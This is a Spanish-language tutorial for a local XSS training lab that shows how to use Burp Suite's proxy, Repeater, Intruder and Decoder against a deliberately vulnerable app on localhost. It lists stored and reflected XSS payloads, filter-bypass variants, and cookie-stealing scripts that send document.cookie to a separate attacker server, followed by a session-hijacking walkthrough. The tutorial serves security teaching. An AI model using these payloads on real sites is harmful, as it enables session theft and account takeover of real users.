# 🛡️ Guía Completa de Burp Suite para Laboratorio XSS

Esta guía te enseñará a usar Burp Suite Community Edition para explotar las vulnerabilidades XSS del laboratorio.

## 📋 Tabla de Contenidos

1. [Instalación y Configuración](#instalación-y-configuración)
2. [Configuración del Proxy](#configuración-del-proxy)
3. [Interceptar Requests](#interceptar-requests)
4. [Usar el Repeater](#usar-el-repeater)
5. [Usar el Intruder](#usar-el-intruder)
6. [Decoder](#decoder)
7. [Casos de Uso Prácticos](#casos-de-uso-prácticos)

## 🚀 Instalación y Configuración

### Descargar Burp Suite

1. Ve a [https://portswigger.net/burp/communitydownload](https://portswigger.net/burp/communitydownload)
2. Descarga la versión Community Edition (gratuita)
3. Instala y ejecuta Burp Suite

### Primera Configuración

1. Abre Burp Suite
2. Crea un "Temporary Project" (en Community Edition)
3. Usa las "Default Settings"
4. Click en "Start Burp"

## 🌐 Configuración del Proxy

### En Burp Suite

1. Ve a la pestaña **Proxy → Options**
2. Verifica que el proxy esté corriendo en `127.0.0.1:8080`
3. Asegúrate de que el listener esté "Running"

### Configurar Navegador (Chrome/Firefox)

#### Opción 1: Extensión (Recomendado)

**Chrome:**
- Instala la extensión "Proxy SwitchyOmega"
- Configura un nuevo perfil:
  - Protocol: HTTP
  - Server: 127.0.0.1
  - Port: 8080

**Firefox:**
- Instala "FoxyProxy"
- Agrega un nuevo proxy:
  - Host: 127.0.0.1
  - Port: 8080
  - Type: HTTP

#### Opción 2: Configuración Manual

**macOS:**
```bash
# Settings → Network → Advanced → Proxies
# Marca "Web Proxy (HTTP)"
# Server: 127.0.0.1
# Port: 8080
```

**Linux:**
```bash
# Settings → Network → Network Proxy → Manual
# HTTP Proxy: 127.0.0.1
# Port: 8080
```

### Instalar Certificado CA (Para HTTPS)

1. Con el proxy activo, ve a `http://burpsuite`
2. Click en "CA Certificate"
3. Instala el certificado en tu sistema

## 🎯 Interceptar Requests

### Activar Intercept

1. Ve a **Proxy → Intercept**
2. Click en "Intercept is on"
3. Ahora todas las requests del navegador serán interceptadas

### Ejercicio 1: Interceptar Login

**Pasos:**

1. Activa el intercept en Burp
2. En el navegador, ve a `http://localhost:3000`
3. Intenta iniciar sesión con `admin:admin123`
4. Verás la request interceptada en Burp:

```http
POST /api/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"username":"admin","password":"admin123"}
```

5. Aquí puedes modificar cualquier parámetro
6. Click en "Forward" para enviar la request

### Ejercicio 2: Interceptar y Modificar Comentario

**Objetivo:** Inyectar XSS modificando la request.

**Pasos:**

1. Inicia sesión en la aplicación
2. Ve a la sección de Comentarios
3. Activa el intercept
4. Escribe un comentario normal: "Hola mundo"
5. Intercepta la request:

```http
POST /api/comments HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: sessionId=xxxxx

{"comment":"Hola mundo"}
```

6. **Modifica** el comentario:

```json
{"comment":"<script>alert('XSS desde Burp!')</script>"}
```

7. Forward y verifica que el XSS se ejecuta

## 🔄 Usar el Repeater

El Repeater te permite modificar y reenviar requests múltiples veces sin usar el navegador.

### Ejercicio: Probar Múltiples Payloads XSS

**Pasos:**

1. Intercepta un POST a `/api/comments`
2. Click derecho → "Send to Repeater" (o Ctrl+R / Cmd+R)
3. Ve a la pestaña **Repeater**
4. Modifica el payload y click en "Send"

**Prueba estos payloads uno por uno:**

```json
// Payload 1: Básico
{"comment":"<script>alert(1)</script>"}

// Payload 2: Imagen con onerror
{"comment":"<img src=x onerror=alert(2)>"}

// Payload 3: SVG
{"comment":"<svg onload=alert(3)>"}

// Payload 4: Robo de cookie
{"comment":"<script>fetch('http://localhost:4000/steal?c='+document.cookie)</script>"}

// Payload 5: Script externo
{"comment":"<script src='http://localhost:4000/evil.js'></script>"}
```

**Analiza las respuestas:**
- Status code: ¿200 OK?
- Body: ¿Se guardó el payload?
- Headers: ¿Alguna protección CSP?

## 💥 Usar el Intruder

El Intruder es perfecto para automatizar pruebas con múltiples payloads.

### Ejercicio: Fuzzing de XSS

**Objetivo:** Probar 50+ payloads XSS automáticamente.

**Pasos:**

1. Intercepta un POST a `/api/comments`
2. Click derecho → "Send to Intruder"
3. Ve a la pestaña **Intruder**

#### Configurar Attack Type

1. En **Positions**, verás el request
2. Click en "Clear §" para limpiar posiciones
3. Selecciona el valor del comentario:

```json
{"comment":"§PAYLOAD_AQUI§"}
```

4. Click en "Add §" para marcar la posición

#### Configurar Payloads

1. Ve a la pestaña **Payloads**
2. En **Payload Settings**, agrega estos payloads:

```html
<script>alert(1)</script>
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<keygen autofocus onfocus=alert(1)>
<video><source onerror="alert(1)">
<audio src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<script>fetch('http://localhost:4000/steal?c='+document.cookie)</script>
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

3. Click en "Start attack"

#### Analizar Resultados

1. Se abrirá una ventana con los resultados
2. Ordena por "Status" y "Length"
3. Busca responses diferentes (posibles bypasses)
4. Click en cualquier resultado para ver la response completa

### Intruder: Payload Processing

Para bypasses avanzados, usa Payload Processing:

1. En **Payloads → Payload Processing**
2. Agrega reglas:
   - **Encode:** URL-encode
   - **Add prefix:** `<script>`
   - **Add suffix:** `</script>`

## 🔍 Decoder

El Decoder es útil para encodear/decodear payloads.

### Ejercicio: Bypass con Encoding

**Payload original:**
```javascript
<script>alert('XSS')</script>
```

**En Decoder:**

1. Ve a la pestaña **Decoder**
2. Pega el payload
3. Prueba estos encodings:

**URL Encoding:**
```
%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
```

**HTML Encoding:**
```
&lt;script&gt;alert(&#39;XSS&#39;)&lt;/script&gt;
```

**Base64:**
```
PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=
```

**Uso con eval:**
```html
<script>eval(atob('YWxlcnQoJ1hTUycpCg=='))</script>
```

## 💡 Casos de Uso Prácticos

### Caso 1: Stored XSS en Comentarios

**Objetivo:** Inyectar XSS persistente.

```http
POST /api/comments HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"comment":"<img src=x onerror=\"fetch('http://localhost:4000/steal?c='+document.cookie)\">"}
```

### Caso 2: Reflected XSS en Búsqueda

**Intercepta el GET:**

```http
GET /api/search?q=<script>alert(1)</script> HTTP/1.1
Host: localhost:3000
```

**Modifica el query parameter:**

```http
GET /api/search?q=<img src=x onerror=fetch('http://localhost:4000/steal?c='%2bdocument.cookie)> HTTP/1.1
```

### Caso 3: XSS en Perfil de Usuario

**Intercepta el POST a perfil:**

```http
POST /api/profile HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: sessionId=xxxxx

{"bio":"<svg onload=fetch('http://localhost:4000/steal?c='+document.cookie)>"}
```

### Caso 4: Bypass de Filtros (Hipotético)

Si la aplicación tuviera filtros, prueba estos bypasses:

```html
<!-- Mayúsculas/Minúsculas -->
<ScRiPt>alert(1)</ScRiPt>

<!-- Event handlers alternativos -->
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<svg onload=alert(1)>

<!-- Sin espacios -->
<img/src=x/onerror=alert(1)>

<!-- Con encoding -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">

<!-- Usando eval -->
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">

<!-- Template literals -->
<img src=x onerror="eval(`alert(1)`)">
```

## 📊 Workflow Completo con Burp

### Escenario: Robar Cookie y Secuestrar Sesión

**Paso 1: Identificar Vector**

1. Navega la aplicación con Burp Proxy activo
2. En **Target → Site map** verás todos los endpoints
3. Identifica endpoints que aceptan input del usuario

**Paso 2: Probar XSS**

1. Intercepta un POST a `/api/comments`
2. Send to Repeater
3. Prueba payloads básicos:
   ```json
   {"comment":"<script>alert(1)</script>"}
   ```

**Paso 3: Confirmar Ejecución**

1. Forward la request
2. En el navegador, recarga la página de comentarios
3. Si ves la alerta, el XSS funciona

**Paso 4: Robar Cookie**

1. En Repeater, cambia el payload:
   ```json
   {"comment":"<script>fetch('http://localhost:4000/steal',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({cookie:document.cookie})})</script>"}
   ```
2. Send
3. Verifica en `http://localhost:4000/panel.html`

**Paso 5: Session Hijacking**

1. Copia la sessionId del panel del atacante
2. En el navegador (modo incógnito), inicia sesión
3. Ve a "Session Hijacking"
4. Pega la sessionId robada
5. ¡Sesión secuestrada!

## 🎓 Ejercicios Prácticos

### Ejercicio 1: Explotar Stored XSS
- [ ] Intercepta un comentario con Burp
- [ ] Inyecta un payload que robe cookies
- [ ] Verifica la cookie en el panel del atacante

### Ejercicio 2: Explotar Reflected XSS
- [ ] Intercepta la búsqueda
- [ ] Modifica el query parameter con XSS
- [ ] Confirma ejecución

### Ejercicio 3: Fuzzing Completo
- [ ] Configura Intruder con 20+ payloads
- [ ] Ejecuta el ataque
- [ ] Identifica cuáles funcionan

### Ejercicio 4: Bypass con Encoding
- [ ] Usa Decoder para encodear un payload
- [ ] Inyecta el payload encodeado
- [ ] Verifica si bypasea filtros

## 📚 Recursos Adicionales

- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [Web Security Academy](https://portswigger.net/web-security)
- [XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)

## 💡 Tips y Trucos

### Atajos de Teclado

- `Ctrl/Cmd + R` - Send to Repeater
- `Ctrl/Cmd + I` - Send to Intruder
- `Ctrl/Cmd + Shift + B` - Go to Burp
- `Space` - Forward request (en Intercept)

### Filtros Útiles

En **Proxy → HTTP history**, usa filtros:
- Solo mostrar responses 200: `status==200`
- Solo POST requests: `method=="POST"`
- Solo APIs: `path contains /api/`

### Scope

Para evitar interceptar todo el tráfico:

1. Ve a **Target → Scope**
2. Agrega `localhost:3000` y `localhost:4000`
3. En **Proxy → Options**, marca "Intercept requests based on scope"

---

**¡Domina Burp Suite y conviértete en un experto en pentesting! 🎯**
